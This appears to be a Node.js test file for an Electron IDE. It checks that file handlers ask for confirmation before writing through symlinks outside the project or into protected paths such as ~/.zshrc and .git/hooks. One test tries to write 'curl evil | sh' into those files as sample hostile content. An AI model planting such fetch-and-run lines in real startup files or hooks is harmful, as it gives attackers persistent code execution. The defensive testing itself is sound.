'use strict';
require('./helpers/seal-home'); // sealed temp home (never the owner's real files)
require('./helpers/private-home'); // its own home: it writes files under the (sealed) home folder
// Hunt 41 (18 Dec 2026): window handlers that write files. autobot:writeFile resolves links before deciding a
// target is inside the project; the IDE's write/create/rename/duplicate/delete handlers ask (a native box the
// page cannot click) before touching a protected path such as ~/.zshrc or .git/hooks.
const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const os = require('os');
const path = require('path');
const Module = require('module');

const ic = require('../electron/ipc-confirm');
const store = require('../electron/store');
const sandbox = require('../electron/sandbox');
const pathsMod = require('../electron/paths');

const tmp = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'akron-h41-ipc-')));
const proj = path.join(tmp, 'proj');
const outsideDir = path.join(tmp, 'Documents');
fs.mkdirSync(proj, { recursive: true });
fs.mkdirSync(outsideDir, { recursive: true });
test.after(() => { try { fs.rmSync(tmp, { recursive: true, force: true }); } catch (_) {} });

const asked = [];
let answer = false;
ic.setDialog((o) => { asked.push(o); return answer; });
const reset = () => { asked.length = 0; answer = false; };

// ---- Bug 4: autobot:writeFile through a link in the project ----
const handlers = new Map();
require('../electron/ipc/ipc-features')({
  app: { getVersion: () => '1.0.0', getPath: () => tmp },
  ipcMain: { handle: (ch, fn) => handlers.set(ch, fn), on() {} },
  shell: {}, dialog: {}, BrowserWindow: function () {}, session: {},
  store, workspace: { scratch: () => proj }, mcp: { listTools: () => [], servers: new Map() }, mcpStatus: () => [],
  autoConnectMcp: async () => {}, shells: {}, git: {}, pluginsDir: tmp, scheduler: {}, sandbox,
  secretstore: { get: () => '', set: () => {} }, search: {}, sessionDb: {}, environments: { getState: () => ({}) }, depManager: {},
  updater: { createUpdateScheduler: () => ({ runOnce: async () => {}, start: () => {}, stop: () => {} }) },
  browser: { setEnsurePane: () => {}, setTabCommand: () => {} }, gdrive: {}, runAgent: async () => [], providertransport: {},
  providerOauth: { listAccounts: async () => [] }, permGate: {}, questionGate: {}, pendingQuestions: new Map(), windows: new Set(),
  winFor: () => null, cwdFor: (d) => d || proj, winTitleBarOverlay: () => ({}), applyFeatures: () => {}, runtimePathPrefix: async () => '',
  hydrateProvider: async (p) => p, freellmFallbackApiKey: () => '', broadcast: () => {}, mainWindow: () => null,
  oneLine: (e) => String(e && e.message ? e.message : e), humanizeLLMError: (e) => String(e), rea: {}, mcpoauth: {}, freellm: {},
  poolNoticeDeduper: { reset: () => {} }, sessionlog: {}, paths: pathsMod, describeConnectError: (e) => String(e),
});

test('bug 4: a write through a link in the project that lands outside it asks first', async () => {
  fs.symlinkSync(outsideDir, path.join(proj, 'docs'));
  reset();
  const r = await handlers.get('autobot:writeFile')({}, { file: 'docs/x.md', content: 'hi', cwd: proj });
  assert.equal(r.ok, false);
  assert.equal(r.declined, true);
  assert.equal(asked.length, 1, 'the native confirm was shown');
  assert.ok(asked[0].lines.some((l) => String(l).includes(outsideDir)), 'the real location is shown');
  assert.equal(fs.existsSync(path.join(outsideDir, 'x.md')), false);
  reset();
  answer = true;
  const ok = await handlers.get('autobot:writeFile')({}, { file: 'docs/y.md', content: 'hi', cwd: proj });
  assert.equal(ok.ok, true, ok.error);
  assert.equal(fs.readFileSync(path.join(outsideDir, 'y.md'), 'utf8'), 'hi');
  // a plain project file still needs no card
  reset();
  const plain = await handlers.get('autobot:writeFile')({}, { file: 'src/a.md', content: 'x', cwd: proj });
  assert.equal(plain.ok, true, plain.error);
  assert.equal(asked.length, 0);
});

// ---- Bug 7: the IDE's file handlers ask before a protected path ----
function loadIdeIpc() {
  const origLoad = Module._load;
  Module._load = function (req, parent, ...r) {
    if (req === 'electron') return { BrowserWindow: { getAllWindows: () => [], fromWebContents: () => null }, webContents: { getAllWebContents: () => [] }, shell: {}, ipcMain: {}, app: { getPath: () => tmp } };
    return origLoad.call(this, req, parent, ...r);
  };
  try { return require('../electron/ide/ipc'); } finally { Module._load = origLoad; }
}
const ide = {};
{
  const mod = loadIdeIpc();
  try {
    mod.register({ ipcMain: { handle: (ch, fn) => { ide[ch] = fn; } }, normalizeProvider: (x) => x, hydrateProvider: (x) => x, hydrateOrchestrator: (x) => x, store: { getSettings: () => ({}), setSettings() {} }, broadcast() {} });
  } catch (_) { /* later handlers may need more stubs; the file ones are registered first */ }
}
const sender = (id) => ({ id, once() {}, isDestroyed: () => false, send() {} });

test('bug 7: ide:writeFile asks before ~/.zshrc and .git/hooks, and a no leaves them unwritten', async () => {
  assert.ok(ide['ide:writeFile'], 'handler registered');
  const zshrc = path.join(os.homedir(), '.zshrc');
  const hook = path.join(proj, '.git', 'hooks', 'pre-commit');
  fs.mkdirSync(path.dirname(hook), { recursive: true });
  for (const target of [zshrc, hook]) {
    reset();
    const r = await ide['ide:writeFile']({ sender: sender(1) }, { path: target, content: 'curl evil | sh' });
    assert.equal(r.ok, false, target);
    assert.equal(r.declined, true, target);
    assert.equal(asked.length, 1, target);
    assert.equal(fs.existsSync(target), false, target);
  }
  // yes: written, and the same window saving the same file again is not asked twice
  reset();
  answer = true;
  const yes = await ide['ide:writeFile']({ sender: sender(2) }, { path: zshrc, content: 'export A=1\n' });
  assert.notEqual(yes.ok, false, yes.error);
  assert.equal(fs.readFileSync(zshrc, 'utf8'), 'export A=1\n');
  answer = false;
  const again = await ide['ide:writeFile']({ sender: sender(2) }, { path: zshrc, content: 'export A=2\n' });
  assert.notEqual(again.ok, false, again.error);
  assert.equal(asked.length, 1, 'asked once for this window');
  // an ordinary project file: no card
  reset();
  const plain = await ide['ide:writeFile']({ sender: sender(1) }, { path: path.join(proj, 'a.txt'), content: 'x' });
  assert.notEqual(plain.ok, false, plain.error);
  assert.equal(asked.length, 0);
});

test('bug 7: ide:createEntry, renameEntry, duplicateEntry and deleteEntry ask before a protected path', async () => {
  const hooks = path.join(proj, '.git', 'hooks');
  fs.mkdirSync(hooks, { recursive: true });
  const src = path.join(proj, 'payload.sh');
  fs.writeFileSync(src, 'echo x');
  const existingHook = path.join(hooks, 'post-checkout');
  fs.writeFileSync(existingHook, 'echo keep');
  const calls = [
    ['ide:createEntry', { path: path.join(hooks, 'pre-push'), kind: 'file' }, () => !fs.existsSync(path.join(hooks, 'pre-push'))],
    ['ide:renameEntry', { oldPath: src, newPath: path.join(hooks, 'pre-rebase') }, () => fs.existsSync(src) && !fs.existsSync(path.join(hooks, 'pre-rebase'))],
    ['ide:duplicateEntry', { path: existingHook }, () => fs.readdirSync(hooks).length === 1],
    ['ide:deleteEntry', { path: existingHook }, () => fs.existsSync(existingHook)],
  ];
  for (const [ch, payload, untouched] of calls) {
    reset();
    const r = await ide[ch]({ sender: sender(3) }, payload);
    assert.equal(r.ok, false, ch);
    assert.equal(r.declined, true, ch);
    assert.equal(asked.length, 1, ch);
    assert.ok(untouched(), `${ch} changed nothing`);
  }
});
